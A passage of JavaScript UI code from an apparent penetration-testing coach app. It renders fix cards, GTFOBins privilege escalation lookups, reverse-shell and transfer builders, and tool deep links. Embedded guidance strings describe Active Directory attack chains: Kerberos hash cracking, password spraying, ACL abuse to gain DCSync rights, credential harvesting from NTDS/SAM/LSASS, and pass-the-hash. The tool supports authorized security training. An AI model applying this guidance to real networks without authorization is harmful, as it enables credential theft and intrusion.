            + (d.portConflictDiag ? ('<div class="fix-card-port-rotate">'
                + (d.portConflictDiag.isProtected ? ('<div class="fix-card-protected-warn">Protected session on :' + esc(d.portConflictDiag.port) + ' (' + esc(d.portConflictDiag.existingLabel) + '). PID termination hints hidden for safety.</div>') : '')
                + '<div class="fix-card-rotate-actions">'
                + '<button type="button" class="btn-primary" data-switch-conflict-port="' + esc(d.portConflictDiag.role + ":" + d.portConflictDiag.nextFreePort) + '" data-dismiss-scope="' + esc(d.factScope || "") + '">Switch This Card to :' + esc(d.portConflictDiag.nextFreePort) + '</button>'
                + '<button type="button" class="btn-ghost" data-open-portfw-drawer="1">Open Ports &amp; Firewall Drawer</button>'
                + '</div></div>') : '')
            + (d.code ? ('<div class="fix-card-cmd-wrap">'
                + '<pre class="fix-card-code"><code>' + esc(d.code) + '</code></pre>'
                + '<button type="button" class="btn-copy fix-card-copy" data-copy="' + U.attr(d.code) + '" title="Copy fix command">Copy Fix</button>'
                + (typeof d.switchMethodIdx === "number" ? ('<button type="button" class="btn-ghost fix-card-switch-method" data-method-goto="' + esc(String(d.switchMethodIdx)) + '" data-action="' + esc(d.switchMethodAction || "") + '" title="Switch active card to Method 2 fallback">Switch to Method 2</button>') : '')
                + '</div>') : '')
            + (d.gotcha ? ('<div class="fix-card-gotcha"><strong>Gotcha / Trap:</strong> ' + esc(d.gotcha) + '</div>') : '')
            + '<div class="fix-card-gotcha"><strong>Next Step:</strong> '
            + (d.nextStepHtml || 'No need to paste this fix output back. Click <strong>Resolved</strong> above (or proceed directly to <strong>#1 Suggested Start</strong> below; this banner clears automatically when your next move succeeds).')
            + '</div>'
            + '</div>'
            + '</div>';
        }).join('')
      + '</div>';
  }
  function nsFillCommandNote(noteTmpl, action, cmdObj, cmdFacts, eng, params, targetIp, filledCmdStr) {
    var txt = String(noteTmpl || '');
    if (!txt || txt.indexOf('{{') < 0) return txt;
    var effTarget = targetIp || (action && action.resolvedContext && action.resolvedContext.target) || '';
    var noteOpts = fillOptsForTarget(eng, params, effTarget, action);
    noteOpts._preserveAction = true;
    if (effTarget) noteOpts.target = effTarget;
    if (action && action.resolvedContext && (!effTarget || action.resolvedContext.target === effTarget)) {
      noteOpts.context = action.resolvedContext;
    }
    var noteCmdRaw = (cmdObj && (cmdObj.web || cmdObj.run)) || '';
    noteOpts.command = noteCmdRaw;
    noteOpts.locus = (OBOL.pack && OBOL.pack.commandExecutionLocus)
      ? OBOL.pack.commandExecutionLocus(cmdObj, action)
      : ((cmdObj && cmdObj.locus === 'onhost') ? 'onhost' : 'remote');
    if (/\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}/i.test(txt)
      && (/\b(?:http\.server|SimpleHTTPServer|updog)\b|\/agent(?:\.exe)?\b|\/tmp\/obol-|\{\{(?:lhttp_port|stage_port)(?:\|[^}]*)?\}\}/i.test(noteCmdRaw) || (action && /^pivot-/i.test(action.id || '')))) {
      var noteStagePort = '';
      var spFromFilled = /\bhttp\.server\s+(\d{1,5})\b|https?:\/\/[^:\/\s]+:(\d{1,5})\//i.exec(String(filledCmdStr || ''));
      if (spFromFilled) noteStagePort = spFromFilled[1] || spFromFilled[2];
      if (!noteStagePort && OBOL.command && typeof OBOL.command.resolveStagingHttpState === 'function') {
        var stInfoNote = OBOL.command.resolveStagingHttpState(eng, cmdFacts, noteOpts.params, { action: action, command: noteCmdRaw, target: targetIp });
        if (stInfoNote && stInfoNote.port) noteStagePort = String(stInfoNote.port);
      }
      if (noteStagePort) {
        noteOpts.extra = Object.assign({}, noteOpts.extra || {}, {
          lhttp_port: noteStagePort,
          stage_port: noteStagePort,
          _stagingHttpPort: true
        });
      }
    }
    return nsFill(txt, cmdFacts, noteOpts).replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
  }

  // Fill a companion-command template through the real pipeline (tokens + Loadout arsenal rewrite), so a
  // field-note setup command carries the operator's actual IP / wordlist paths / tool invocations.
  function nsFill(tmpl, facts, paramsOrOpts) {
    try {
      var fOpts = (paramsOrOpts && paramsOrOpts.params && paramsOrOpts.workspace)
        ? paramsOrOpts
        : { params: paramsOrOpts, profile: (OBOL.store.active() || {}).profile, workspace: OBOL.workspace.tokens(OBOL.store.active()) };
      var rawTmpl = String(tmpl && tmpl.cmd || tmpl);
      if (fOpts._preserveAction && fOpts.action && OBOL.command && OBOL.command.fillTemplate) {
        var noteFilled = OBOL.command.fillTemplate(rawTmpl, facts, fOpts);
        return OBOL.command.applyArsenal ? OBOL.command.applyArsenal(noteFilled, fOpts.action, fOpts.arsenal) : noteFilled;
      }
      return OBOL.command.fillCommand({ commands: [{ run: rawTmpl }] }, facts, fOpts, 0).filled;
    } catch (e) { return String(tmpl && tmpl.cmd || tmpl); }
  }
  // One "Set Up First" row: a labelled, copy-ready command. srcTag marks a command surfaced from another
  // move (so the learner knows it is reused from a canonical place, not re-stated here).
  function nsSetupStep(label, cmd, srcTag) {
    return '<div class="ns-setup-step">'
      + (label ? '<div class="ns-setup-l">' + esc(label) + (srcTag ? ' <span class="ns-setup-src">' + esc(srcTag) + '</span>' : '') + '</div>' : '')
      + '<div class="ns-setup-cmd"><code>' + esc(cmd) + '</code>'
      + '<button class="btn-copy ns-setup-copy" data-copy="' + U.attr(cmd) + '" title="Copy" aria-label="Copy command">' + OBOL.ic('clip') + '</button></div></div>';
  }
  // Surface another move's command(s) as prerequisite steps, pulled live from the loaded packs and filled
  // through the real pipeline. This is how a field note reuses the Shells lane's catcher / reverse-shell /
  // transfer one-liners instead of re-authoring them, so there is one source of truth.
  function nsReuseSteps(refId, facts, params) {
    var pack; try { pack = OBOL.packs.actions(); } catch (e) { return ''; }
    var m = null; for (var i = 0; i < pack.length; i++) { if (pack[i].id === refId) { m = pack[i]; break; } }
    if (!m) return '';
    var filled;
    try { filled = OBOL.command.fillAll(m, facts, { params: params, profile: (OBOL.store.active() || {}).profile, workspace: OBOL.workspace.tokens(OBOL.store.active()) }); }
    catch (e) { filled = (m.commands || []).map(function (c) { return { filled: c.run }; }); }
    var cmd = (filled[0] && filled[0].filled) || ((m.commands || [])[0] || {}).run || '';
    return cmd ? nsSetupStep(m.title, cmd, 'reused') : '';
  }
  // The automatic post-success block. Two distinct cases, because the right orientation differs:
  //   - a NEW shell (foothold / access.shell): get your bearings and fix the half-broken shell; or
  //   - an ELEVATION to root / SYSTEM (access.admin/root/system, no new shell): confirm the new identity and
  //     grab the proof flag in the same window.
  // Derived from the move's produces, so it covers every lane with no per-move authoring, and a privesc move
  // never wrongly tells a root user to fix their PTY.
  var NEW_SHELL_RE = /^foothold\.|^access\.shell$/;
  var ELEVATED_RE = /^access\.(admin|system|root)$/;
  function nsOnceYouAreIn(move, facts, params) {
    if (!move) return '';
    var p = move.produces || [];
    var newShell = p.some(function (k) { return NEW_SHELL_RE.test(k); });
    var elevated = !newShell && p.some(function (k) { return ELEVATED_RE.test(k); });
    if (!newShell && !elevated) return '';
    var O = OBOL.ORIENT || {};
    var actEng = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var flagsOn = (OBOL.profile && OBOL.profile.hasFlags && actEng && actEng.profile) ? OBOL.profile.hasFlags(actEng.profile) : true;

    if (newShell) {
      var isWin = p.indexOf('foothold.windows') >= 0;
      var isLin = p.indexOf('foothold.linux') >= 0 || p.indexOf('access.shell') >= 0;
      if (!isWin && !isLin) isLin = true;
      var orient = '';
      if (isLin && O.linux) orient += nsSetupStep(O.linux.label, O.linux.cmd);
      if (isWin && O.windows) orient += nsSetupStep(O.windows.label, O.windows.cmd);
      var leadTxt = flagsOn
        ? 'You have a shell. Get your bearings first, then the Cockpit ranks your next moves. Do not forget to grab the flag.'
        : 'You have a shell. Get your bearings and record your host identity first, then the Cockpit ranks privilege escalation, credential harvesting, and lateral movement.';
      var html = '<p class="ns-cn-h">Once You Are In</p>'
        + '<p class="ns-oyi-lead">' + leadTxt + '</p>';
      if (orient) html += '<div class="ns-setup">' + orient + '</div>';
      // The PTY stabilization is a real multi-step, two-machine sequence, so it is NOT crammed into one copy
      // box: it renders as ordered, machine-labelled steps (Linux shells only; Windows needs no PTY fix).
      if (isLin && OBOL.renderPtySteps) html += OBOL.renderPtySteps();
      return html;
    }
    // Elevation: you already have a working shell and just became root/SYSTEM. No PTY to fix.
    var win = p.indexOf('access.system') >= 0;
    if (!flagsOn) {
      var pocCmd = win ? 'whoami /all & hostname & ipconfig' : 'id; hostname; ip -4 addr | grep inet';
      return '<p class="ns-cn-h">You Have ' + (win ? 'SYSTEM' : 'Root') + ' Now</p>'
        + '<p class="ns-oyi-lead">Confirm administrative access with your host identity in one terminal frame for the report, then proceed to credential harvesting (NTDS / SAM / LSASS / SSH keys) and lateral movement.</p>'
        + '<div class="ns-setup">' + nsSetupStep('Record PoC Administrative Identity', pocCmd, 'proof') + '</div>';
    }
    var flagMove = win ? 'flag-hunt-root-windows' : 'flag-hunt-root-linux';
    return '<p class="ns-cn-h">You Have ' + (win ? 'SYSTEM' : 'Root') + ' Now</p>'
      + '<p class="ns-oyi-lead">Capture the proof flag with your new identity in the same window. One screenshot proves all of it, and that is what the exam grades.</p>'
      + '<div class="ns-setup">' + nsReuseSteps(flagMove, facts, params) + '</div>';
  }
  // "Learn More": the canonical, comprehensive source for the whole technique family, so a learner is never
  // left with just the one example command. Reuses the pack's own `refs` (the same links the Learn tab uses,
  // one source of truth) plus a curated best-pick per move (OBOL.FIELD_MOVE[id].refs), including the
  // interactive "back ends" that beat any static command (revshells.com, CrackStation, GTFOBins).
  var REF_HOSTS = {
    'gtfobins.github.io': 'GTFOBins', 'book.hacktricks.wiki': 'HackTricks', 'hacktricks.wiki': 'HackTricks',
    'portswigger.net': 'PortSwigger Academy', 'swisskyrepo.github.io': 'PayloadsAllTheThings',
    'github.com': 'GitHub', 'thehacker.recipes': 'The Hacker Recipes', 'netexec.wiki': 'NetExec Wiki',
    'hashcat.net': 'hashcat', 'crackstation.net': 'CrackStation', 'revshells.com': 'revshells.com',
    'owasp.org': 'OWASP', 'ired.team': 'ired.team', '0xdf.gitlab.io': '0xdf', 'ippsec.rocks': 'IppSec',
    'exploit-db.com': 'Exploit-DB', 'attack.mitre.org': 'MITRE ATT&CK',
  };
  function refLabel(url) {
    try { var h = new URL(url).hostname.replace(/^www\./, ''); return REF_HOSTS[h] || h; } catch (e) { return 'reference'; }
  }
  // GTFOBins resolver block: for the sudo / SUID moves, surface the EXACT escape for each binary the parser
  // already identified from pasted output, pre-filled and copy-ready, with the deep link to the exact page.
  // Also a live lookup box so a learner can type any binary and get the escape, even before a fact exists.
  function nsGtfoRow(it) {
    var head = '<div class="ns-gtfo-bin">' + esc(it.bin)
      + '<a class="ns-gtfo-link" href="' + U.attr(it.url) + '" target="_blank" rel="noopener noreferrer">GTFOBins <span aria-hidden="true">↗</span></a></div>';
    var body = it.command
      ? '<div class="ns-setup-cmd"><code>' + esc(it.command) + '</code>'
        + '<button class="btn-copy ns-setup-copy" data-copy="' + U.attr(it.command) + '" title="Copy" aria-label="Copy command">' + OBOL.ic('clip') + '</button></div>'
      : '<div class="ns-gtfo-none">GTFOBins lists an escape for this one. Open the page for the exact command (it wraps another tool, so it is best read there).</div>';
    return '<div class="ns-gtfo-row">' + head + body + '</div>';
  }
  function nsGtfobins(move, facts) {
    if (!move || !OBOL.resolve || !OBOL.resolve.gtfobinsForMove) return '';
    var r = OBOL.resolve.gtfobinsForMove(move.id, facts);
    if (!r) return '';
    var ctxLabel = r.context === 'suid' ? 'SUID' : (r.context === 'doas' ? 'doas' : 'Sudo');
    var rows = r.items.map(nsGtfoRow).join('');
    var intro = r.items.length
      ? '<p class="ns-oyi-lead">OBOL found ' + r.items.length + ' that GTFOBins can turn into a root shell. Here ' + (r.items.length === 1 ? 'is' : 'are') + ' the exact escape' + (r.items.length === 1 ? '' : 's') + ':</p>'
      : '<p class="ns-oyi-lead">Paste your ' + (r.context === 'suid' ? 'SUID list' : (r.context === 'doas' ? '<code>/etc/doas.conf</code>' : '<code>sudo -l</code>')) + ' output on Evidence and OBOL fills the exact escape here. Or look one up now:</p>';
    var lookup = '<div class="ns-gtfo-lookup"><label class="cmd-fill-lbl"><span>Look Up A Binary</span>'
      + '<input class="ns-gtfo-input" data-ctx="' + r.context + '" placeholder="e.g. find, awk, vim, less" autocomplete="off" spellcheck="false"></label>'
      + '<div class="ns-gtfo-result" aria-live="polite"></div></div>';
    return '<p class="ns-cn-h">GTFOBins: Exact ' + ctxLabel + ' Escape</p>' + intro
      + (rows ? '<div class="ns-setup">' + rows + '</div>' : '') + lookup;
  }
  // "Build In Tools": deep link a move to the exact Tool Builder, pre-selecting the protocol / recipe /
  // mode most relevant to the move, so the card lands ready to tune instead of on a blank tool. The link
  // is #/tools/<builderId>/<selector>; the Tools route applies the selector (a recipe id, a protocol
  // value, or a hashcat/john mode). Classify by the move's tool + id/title + produces, all authored data.
  var TOOL_TO_BUILDER = {
    nxc: 'tb-nxc', netexec: 'tb-nxc', crackmapexec: 'tb-nxc', cme: 'tb-nxc',
    hashcat: 'tb-hashcat', john: 'tb-john',
    'evil-winrm': 'tb-evilwinrm', evilwinrm: 'tb-evilwinrm',
    hydra: 'tb-hydra', kerbrute: 'tb-kerbrute',
    ffuf: 'tb-ffuf', gobuster: 'tb-gobuster-ferox', feroxbuster: 'tb-gobuster-ferox',
    sqlmap: 'tb-sqlmap', curl: 'tb-curl', nmap: 'tb-nmap', rustscan: 'tb-rustscan',
    secretsdump: 'tb-secretsdump', 'impacket-secretsdump': 'tb-secretsdump',
    getuserspns: 'tb-getuserspns', 'impacket-getuserspns': 'tb-getuserspns',
    getnpusers: 'tb-getnpusers', 'impacket-getnpusers': 'tb-getnpusers',
    certipy: 'tb-certipy', 'certipy-ad': 'tb-certipy',
    mssqlclient: 'tb-mssqlclient', 'impacket-mssqlclient': 'tb-mssqlclient',
    bloodyad: 'tb-bloodyad', coercer: 'tb-coercer', ntlmrelayx: 'tb-ntlmrelayx',
    responder: 'tb-responder', wpscan: 'tb-wpscan', smbmap: 'tb-smbmap', smbclient: 'tb-smbclient',
    wmiexec: 'tb-impacket-exec', 'impacket-wmiexec': 'tb-impacket-exec', psexec: 'tb-impacket-exec',
    'impacket-psexec': 'tb-impacket-exec', atexec: 'tb-impacket-exec', smbexec: 'tb-impacket-exec',
    ldapsearch: 'tb-ldapsearch', psql: 'tb-psql', mysql: 'tb-mysql',
    'bloodhound-python': 'tb-bloodhound-python', bloodhound: 'tb-bloodhound-python', masscan: 'tb-masscan',
  };
  // True if the Tools surface actually has a builder for this id/name (so we do not deep-link a move to a
  // tool that has no builder, which would land on the wrong tool). Needs OBOL.TOOLSET, loaded once the
  // Tools tab has been opened; a mapped TOOL_TO_BUILDER id is always a real builder, so it never needs this.
  function builderExists(name) {
    try { return (OBOL.TOOLSET || []).some(function (b) { return b.id === name || String(b.tool || '').toLowerCase() === name || (b.equips || []).some(function (t) { return String(t).toLowerCase() === name; }); }); }
    catch (e) { return false; }
  }
  function nsToolTarget(move) {
    if (!move) return null;
    var tool = String(move.tool || (move.tools && move.tools[0]) || '').toLowerCase();
    if (!tool) return null;
    var builder = TOOL_TO_BUILDER[tool];
    if (!builder) { if (!builderExists(tool)) return null; builder = tool; } // suppress the link for a tool OBOL has no builder for
    var idt = ((move.id || '') + ' ' + (move.title || '')).toLowerCase();
    var pt = (move.produces || []).join(' ').toLowerCase() + ' ' + idt;
    var sel = '';
    if (builder === 'tb-nxc') {
      if (/kerberoast/.test(idt)) sel = 'kerberoast';
      else if (/as.?rep/.test(idt)) sel = 'asrep';
      else if (/bloodhound/.test(idt)) sel = 'bloodhound';
      else if (/ntds|dcsync/.test(idt)) sel = 'ntds';
      else if (/\bspider\b/.test(idt)) sel = 'spider';
      else if (/\blaps\b/.test(idt)) sel = 'laps-smb';
      else if (/\bsam\b/.test(idt)) sel = 'sam';
      else if (/\blsa\b/.test(idt)) sel = 'lsa';
      else if (/share/.test(idt)) sel = 'shares';
      else if (/password policy|pass.?pol/.test(idt)) sel = 'pass-pol';
      else if (/rid.?(brute|cycl)/.test(idt)) sel = 'rid-brute';
      else if (/winrm|remote (exec|command|shell)/.test(idt)) sel = 'winrm-check';
      else if (/mssql|sql server/.test(idt)) sel = 'mssql-check';
      else if (/\bftp\b/.test(idt)) sel = 'ftp-check';
      else if (/user list|\busers?\b|enumerate user|userlist/.test(idt)) sel = 'users';
      else if (/validate|confirm (a )?cred|check cred/.test(idt)) sel = 'validate';
    } else if (builder === 'tb-hashcat') {
      if (/kerberoast|krb5tgs|\btgs\b/.test(pt)) sel = '13100';
      else if (/as.?rep|krb5asrep/.test(pt)) sel = '18200';
      else if (/netntlmv2/.test(pt)) sel = '5600';
      else if (/\bntlm\b|ntds|nt hash|dcc|mscache|secretsdump/.test(pt)) sel = '1000';
    } else if (builder === 'tb-john') {
      if (/kerberoast|krb5tgs|\btgs\b/.test(pt)) sel = 'krb5tgs';
      else if (/as.?rep|krb5asrep/.test(pt)) sel = 'krb5asrep';
      else if (/netntlmv2/.test(pt)) sel = 'netntlmv2';
      else if (/\bntlm\b|ntds|nt hash/.test(pt)) sel = 'NT';
    }
    return { builder: builder, sel: sel };
  }
  function nsBuildInTools(move) {
    var tt = nsToolTarget(move);
    if (!tt) return '';
    return '<a class="btn-ghost" href="#/tools/' + esc(tt.builder) + (tt.sel ? '/' + esc(tt.sel) : '') + '">Build In Tools</a>';
  }

  // "Build In Workbench": deep links from a move to the Workbench tool that helps with it. Presentation
  // only, it never changes which command the coach ranks. Classify by what the move PRODUCES and the tools
  // it uses (both authored in the pack), so it stays correct as the pack evolves.
  var WB_DIR_TOOLS = { gobuster: 1, ffuf: 1, feroxbuster: 1, dirb: 1, dirbuster: 1, wfuzz: 1 };
  function nsWorkbenchTargets(move) {
    if (!move) return [];
    var tools = {}; if (move.tool) tools[String(move.tool).toLowerCase()] = 1;
    (move.tools || []).forEach(function (t) { if (t) tools[String(t).toLowerCase()] = 1; });
    var produces = (move.produces || []).join(' ');
    var idt = (move.id || '') + ' ' + (move.title || '');
    var out = [], seen = {};
    function add(tab, label) { if (!seen[tab]) { seen[tab] = 1; out.push({ tab: tab, label: label }); } }

    // a hash to crack or identify
    if (/\bhash\./.test(produces) || tools.hashcat || tools.john || /roast|ntds|secretsdump|lsass|\bsam\b|dcsync|hashdump/i.test(idt)) {
      add('hashid', 'Identify / Crack In Workbench');
    }
    // password spraying
    if (/password.?spray|\bspray\b/i.test(idt)) {
      add('spray', 'Plan Spray In Workbench');
    }
    // a sudo / SUID / doas / LOLBAS escape
    if (move.id === 'sudo-abuse' || move.id === 'suid-gtfobins' || move.id === 'doas-abuse' || /gtfobins|lolbas/i.test(idt)) {
      add('gtfobins', 'Open GTFOBins & LOLBAS');
    }
    // pivoting / port forwarding / tunneling
    if (/pivot|port.?forward|tunnel|chisel|ligolo|socat|proxychains|internal.?port/i.test(idt) || /\bpivot\./.test(produces)) {
      add('pivot', 'Build Pivot / Tunnel');
    }
    // file transfer / staging tools (linpeas, winpeas, pspy, sharphound, potato)
    if (/linpeas|winpeas|pspy|sharphound|potato|file.?transfer|stage.?tool|upload.?payload/i.test(idt)) {
      add('transfer', 'Build File Transfer');
    }
    // WEB content discovery / vhosts only. Gate on the actual tools (gobuster/ffuf/feroxbuster/dirb/
    // wfuzz), or a title that is unambiguously about web fuzzing. NOT a bare "discovery" (that matched
    // "Nmap Fast TCP Open-Port Discovery" and wrongly offered a wordlist on the first scan).
    var usesDirTool = Object.keys(tools).some(function (k) { return WB_DIR_TOOLS[k]; });
    if (usesDirTool || /content discovery|directory brute|directory fuzz|web.?fuzz|virtual host|vhost|subdomain enum/i.test(idt)) {
      var wlTask = /vhost|virtual host|subdomain/i.test(idt) ? 'subdomains' : 'dirs';
      add('wordlists/' + wlTask, 'Pick A Wordlist');
    }
    // a reverse shell / listener
    if (/foothold\.|access\.shell/.test(produces) || tools.nc || tools.ncat || tools.socat || tools.msfvenom || /reverse shell|listener|\brevshell\b/i.test(idt)) {
      add('revshell', 'Build A Reverse Shell');
    }
    // JWT
    if (/\bjwt\b|json web token/i.test(idt)) add('jwt', 'Forge / Sign JWT');
    // manual SQL injection: the Workbench builds the payloads step by step
    if (/sql injection|sqli|sql-inj/i.test(idt)) add('sqli', 'Build The SQLi');
    // payloads that often need encoding or evasion (LFI/traversal, command injection, XSS)
    if (/command inj|cmdi|local file inclusion|\blfi\b|traversal|\bxss\b|cross-site script/i.test(idt)) add('codec', 'Encode / Evasion Payload');
    return out.slice(0, 2);
  }
  function nsWorkbench(move) {
    var targets = nsWorkbenchTargets(move);
    if (!targets.length) return '';
    return '<div class="ns-wb"><span class="ns-wb-l">Build In Workbench</span>'
      + targets.map(function (t) {
          return '<a class="ns-wb-link" href="#/workbench/' + esc(t.tab) + '">' + esc(t.label)
            + '<span class="ns-wb-arrow" aria-hidden="true">→</span></a>';
        }).join('') + '</div>';
  }

  function nsLearnMore(move) {
    if (!move) return '';
    var out = [], seen = {};
    var curated = ((OBOL.FIELD_MOVE || {})[move.id] || {}).refs || [];
    curated.forEach(function (r) { var u = r.url || r; var l = r.label || refLabel(u); if (u && !seen[u]) { seen[u] = 1; out.push({ url: u, label: l }); } });
    (move.refs || []).forEach(function (u) { if (u && !seen[u]) { seen[u] = 1; out.push({ url: u, label: refLabel(u) }); } });
    if (!out.length) return '';
    out = out.slice(0, 5);
    return '<p class="ns-cn-h">Learn More</p><div class="ns-learn">'
      + out.map(function (r) {
          return '<a class="ns-learn-link" href="' + U.attr(r.url) + '" target="_blank" rel="noopener noreferrer">'
            + esc(r.label) + '<span class="ns-learn-ext" aria-hidden="true">↗</span></a>';
        }).join('')
      + '</div>';
  }
  function dynamicPivots(move) {
    if (!move) return [];
    var prod = move.produces || [];
    var out = [];
    var actEng = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var flagsOn = (OBOL.profile && OBOL.profile.hasFlags && actEng && actEng.profile) ? OBOL.profile.hasFlags(actEng.profile) : true;
    if (prod.indexOf('hash.tgs') >= 0 || prod.indexOf('hash.asrep') >= 0) {
      out.push({ trigger: 'Kerberos Hash Recovered', action: 'Feed hash to Hashcat (-m 13100 for TGS, -m 18200 for AS-REP) against rockyou.txt wordlist.' });
    }
    if (prod.indexOf('credential.validated') >= 0 || prod.indexOf('smb.authenticated') >= 0) {
      out.push({ trigger: 'Validated Domain Credential', action: 'Test administrative shares (C$, ADMIN$) with NetExec for (Pwn3d!) status, or collect domain graph with BloodHound.' });
    }
    if (prod.indexOf('ad.user_list') >= 0) {
      out.push({ trigger: 'Usernames Enumerated', action: 'Sweep for pre-authentication disabled accounts (GetNPUsers.py) and spray known passwords with NetExec.' });
    }
    if (prod.indexOf('ad.attack_paths') >= 0 || prod.indexOf('ad.acl_lead') >= 0) {
      out.push({ trigger: 'Control Path Identified', action: 'Abuse target ACL (GenericAll / WriteDacl) via bloodyAD to force password reset or grant DCSync rights.' });
    }
    if (prod.indexOf('loot.ntds') >= 0 || prod.indexOf('access.admin') >= 0 || prod.indexOf('access.system') >= 0) {
      out.push({ trigger: 'Administrative Compromise', action: 'Replicate domain hashes with secretsdump DCSync or Pass-the-Hash (PtH) across internal segment.' });
    }
    if (prod.some(function (k) { return /^foothold\./.test(k); })) {
      out.push({
        trigger: 'Initial Shell Landed',
        action: flagsOn
          ? 'Stabilize PTY session, run situational awareness (whoami /priv), and locate user.txt flag.'
          : 'Stabilize PTY session, run situational awareness (whoami /priv), and enumerate local credentials and privilege escalation vectors.'
      });
    }
    if (!out.length && prod.length) {
      out.push({ trigger: 'Move Completed', action: 'Minted facts advance the Cockpit frontier; check Ready Now for the next unlocked commands.' });
    }
    return out;
  }

  function nsDoctorBlock(d, facts) {
    var code = d.code || '';
    if (code) {
      var act = OBOL.store ? OBOL.store.active() : null;
      var f = facts || (act && act.facts) || [];
      var p = (act && act.params) || {};
      var docEdb = nsFill('{{edb_file}}', f, p);
      if (docEdb === '{{edb_file}}' || /^<.*>$/.test(docEdb)) docEdb = '';
      var docHostDom = nsFill('{{dc_fqdn}}', f, p);
      if (!docHostDom || docHostDom === '{{dc_fqdn}}' || /^<.*>$/.test(docHostDom)) docHostDom = nsFill('{{domain}}', f, p);
      if (!docHostDom || docHostDom === '{{domain}}' || /^<.*>$/.test(docHostDom)) docHostDom = '<host.domain>';
      var nsSkewOff = _resolveDoctorSkewOffset(f, act);
      var nsSkewDc = (act && act.activeTarget) || nsFill('{{target}}', f, p) || '127.0.0.1';
      if (/^<.*>$|\{\{/.test(nsSkewDc)) nsSkewDc = '127.0.0.1';
      var tmpl0 = String(code);
      var hasSkewPlaceholder = tmpl0.indexOf('<skew_offset>') >= 0 || tmpl0.indexOf('<kerberos_command>') >= 0;
      var nsKrbCmd = hasSkewPlaceholder ? _latestFailedKerberosCommand(act, nsSkewDc) : '';
      if (hasSkewPlaceholder && !nsSkewOff) {
        tmpl0 = tmpl0.replace(/faketime\s+-f\s+['"]?<skew_offset>['"]?/i,
          'faketime "$(DC_T=$(rdate -n -p ' + nsSkewDc + ' 2>/dev/null || net time -S ' + nsSkewDc + ' 2>/dev/null); date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')"');
      }
      var tmpl = tmpl0
        .replace(/<(?:dc-ip|target-ip|target)>/g, '{{target}}')
        .replace(/<(?:user|username|svc|target-user)>/g, '{{user}}')
        .replace(/<pass>/g, "'{{password}}'")
        .replace(/<domain>/g, '{{domain}}')
        .replace(/<group>/g, '{{joined_group}}')
        .replace(/<host\.domain>/g, docHostDom)
        .replace(/<skew_offset>/g, nsSkewOff)
        .replace(/<kerberos_command>/g, nsKrbCmd || 'date')
        .replace(/<share>/g, '{{share}}')
        .replace(/<hashfile>/g, '{{hashfile}}')
        .replace(/<lhost>/g, '{{lhost}}')
        .replace(/<exploit\.py>/g, docEdb || 'exploit.py')
        .replace(/<exploit\.c>/g, docEdb || 'exploit.c')
        .replace(/<exploit\.java>/g, (docEdb && /\.java$/i.test(docEdb)) ? docEdb : 'Exploit.java')
        .replace(/<script>/g, docEdb || 'script.sh');
      code = nsFill(tmpl, f, p).replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
    }
    var docTitle = String(d.title || '').replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
    var docWhy = String(d.why || '').replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
    var docBody = String(d.body || '').replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
    var docGotcha = String(d.gotcha || '').replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
    return '<div class="ns-doctor"><div class="ns-doctor-h">' + OBOL.ic('shield') + ' ' + esc(docTitle) + '</div>'
      + (docWhy ? ('<div class="ns-doctor-why"><strong>Root Cause:</strong> ' + esc(docWhy) + '</div>') : '')
      + '<p>' + esc(docBody) + '</p>' + (code ? '<pre class="ns-doctor-code"><code>' + esc(code) + '</code></pre>'
        + '<div class="ns-doctor-actions"><button type="button" class="btn-copy" data-copy="' + U.attr(code) + '">Copy Fix</button></div>' : '')
      + (docGotcha ? ('<div class="ns-doctor-gotcha"><strong>Gotcha / Trap:</strong> ' + esc(docGotcha) + '</div>') : '')
      + (d.nextStepHtml ? ('<div class="ns-doctor-gotcha"><strong>Next Step:</strong> ' + d.nextStepHtml + '</div>') : '')
      + '</div>';
  }

  // "See It Run": the Learn-style command + sample output, inline on the field-note card and toggleable.
  // Reuses OBOL.study.replayFor (the exact invocation + captured output the Learn Watch pane shows), so a
  // learner sees what the command looks like run and the output to expect, without leaving Next Steps. The
  // on/off choice persists (localStorage), so once you turn it on it stays on across every move.
  function exampleOn() { try { var v = localStorage.getItem('obol.show-example'); return v === null ? true : v === '1'; } catch (e) { return true; } }
  function nsExampleBlock(move, idx, cmdText) {
    if (!move || !OBOL.study || !OBOL.study.replayFor) return '';
    var rp = null; try { rp = OBOL.study.replayFor(move.id, idx, cmdText, { fromPackCommand: true }); } catch (e) { rp = null; }
    if (!rp || !rp.hasOutput || rp.syntheticOutput || !rp.steps || !rp.steps.length) return ''; // only promise it where real output exists
    var open = exampleOn();
    var isLinuxMove = !!(Array.isArray(move.os) && move.os.indexOf('linux') >= 0 && move.os.indexOf('windows') < 0);
    var promptFor = function (where, cmdSample) {
      if (where !== 'host') return 'kali$';
      if (isLinuxMove || /(?:^|\s)(?:\/tmp\/|\/etc\/|\/var\/|chmod\s|sudo\s|uname\s|find\s+\/)/.test(String(cmdSample || ''))) return 'target$';
      return 'C:\\>';
    };
    var body = rp.steps.map(function (s) {
      var head = rp.multi ? ('<div class="ns-ex-step">' + (s.where === 'host' ? 'On the target' : 'On your box') + '</div>') : '';
      var cmdLine = '<div class="rp-line rp-cmd"><span class="rp-prompt' + (s.where === 'host' ? ' host' : '') + '">' + promptFor(s.where, s.command) + '</span> ' + esc(s.command) + '</div>';
      var stepSig = s.sig || rp.signal;
      var stepTeach = s.teach || rp.teach;
      var outs = (s.outputLines || []).map(function (ln) {
        var hot = stepSig && String(ln).indexOf(stepSig) >= 0;
        return '<div class="rp-line rp-out' + (hot ? ' hot' : '') + '">' + esc(ln || ' ') + '</div>'
          + (hot && stepTeach ? '<div class="rp-cap">\u2190 ' + esc(stepTeach) + '</div>' : '');
      }).join('');
      return head + cmdLine + outs;
    }).join('');
    return '<div class="ns-ex' + (open ? ' open' : '') + '">'
      + '<button type="button" class="ns-ex-toggle" data-ex-toggle aria-expanded="' + (open ? 'true' : 'false') + '">'
      + '<span class="ns-ex-caret" aria-hidden="true">\u25B8</span> See It Run'
      + '<span class="ns-ex-sub">a real run of this command and the output you would see</span></button>'
